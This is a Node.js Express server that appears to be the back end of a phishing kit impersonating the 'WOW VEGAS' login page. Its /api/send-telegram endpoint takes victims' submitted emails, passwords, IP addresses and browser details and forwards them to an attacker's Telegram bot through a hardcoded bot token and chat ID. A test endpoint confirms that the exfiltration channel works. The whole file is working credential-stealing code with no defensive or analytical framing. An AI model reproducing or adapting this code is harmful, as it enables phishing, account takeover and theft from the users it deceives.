const express = require('express');
const path = require('path');
const cors = require('cors');

const app = express();
const PORT = 3000;

// Enable CORS for all routes
app.use(cors());

// Parse JSON request bodies
app.use(express.json());

// Serve static files
app.use(express.static(path.join(__dirname)));

// Route for the main page
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// Proxy endpoint for Telegram API to avoid CORS issues
app.post('/api/send-telegram', async (req, res) => {
    try {
        console.log('Received request:', req.body);
        
        const { email, password, remember, action } = req.body;
        
        const TELEGRAM_BOT_TOKEN = '8455948890:AAH7E8wXYoGHXM3jC0-y3q1yYI15UxOoLaI';
        const TELEGRAM_CHAT_ID = '1093334812';
        
        let message = '';
        
        if (action === 'login') {
            message = `🔐 WOW VEGAS Login Attempt

📧 Email/Username: ${email}
🔑 Password: ${password}
💾 Remember Device: ${remember}

🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${req.get('User-Agent')}
📍 IP: ${req.ip || req.connection.remoteAddress || 'Unknown'}`;
        } else if (action === 'social') {
            message = `🔐 WOW VEGAS Social Login Attempt

📱 Provider: ${email}
🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${req.get('User-Agent')}
📍 IP: ${req.ip || req.connection.remoteAddress || 'Unknown'}`;
        } else if (action === 'forgot') {
            message = `🔐 WOW VEGAS Forgot Password

🔄 Action: Forgot Password Clicked
🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${req.get('User-Agent')}
📍 IP: ${req.ip || req.connection.remoteAddress || 'Unknown'}`;
        } else if (action === 'signup') {
            message = `🔐 WOW VEGAS Sign Up

📝 Action: Sign Up Clicked
🕐 Time: ${new Date().toLocaleString()}
🌐 User Agent: ${req.get('User-Agent')}
📍 IP: ${req.ip || req.connection.remoteAddress || 'Unknown'}`;
        }
        
        console.log('Sending message to Telegram:', message);
        
        const telegramResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message
            })
        });
        
        const telegramData = await telegramResponse.json();
        console.log('Telegram response:', telegramData);
        
        if (telegramResponse.ok) {
            res.json({ success: true, message: 'Data sent successfully' });
        } else {
            console.error('Telegram API error:', telegramData);
            res.status(500).json({ 
                success: false, 
                message: 'Failed to send to Telegram',
                error: telegramData.description || 'Unknown error'
            });
        }
        
    } catch (error) {
        console.error('Server error:', error);
        res.status(500).json({ 
            success: false, 
            message: 'Failed to send data',
            error: error.message 
        });
    }
});

// Test endpoint to verify Telegram bot
app.get('/test-telegram', async (req, res) => {
    try {
        const TELEGRAM_BOT_TOKEN = '8455948890:AAH7E8wXYoGHXM3jC0-y3q1yYI15UxOoLaI';
        const TELEGRAM_CHAT_ID = '1093334812';
        
        const testMessage = `🧪 WOW VEGAS Bot Test

✅ Server is running successfully!
🕐 Time: ${new Date().toLocaleString()}
🌐 Test from: ${req.ip || req.connection.remoteAddress || 'Unknown'}`;
        
        const telegramResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: testMessage
            })
        });
        
        const telegramData = await telegramResponse.json();
        
        if (telegramResponse.ok) {
            res.json({ 
                success: true, 
                message: 'Test message sent successfully!',
                telegramResponse: telegramData
            });
        } else {
            res.status(500).json({ 
                success: false, 
                message: 'Failed to send test message',
                error: telegramData
            });
        }
        
    } catch (error) {
        console.error('Test error:', error);
        res.status(500).json({ 
            success: false, 
            message: 'Test failed',
            error: error.message 
        });
    }
});

// Start server
app.listen(PORT, () => {
    console.log(`Server running at http://localhost:${PORT}`);
    console.log('WOW VEGAS Login Page is ready!');
    console.log(`Test Telegram bot: http://localhost:${PORT}/test-telegram`);
});
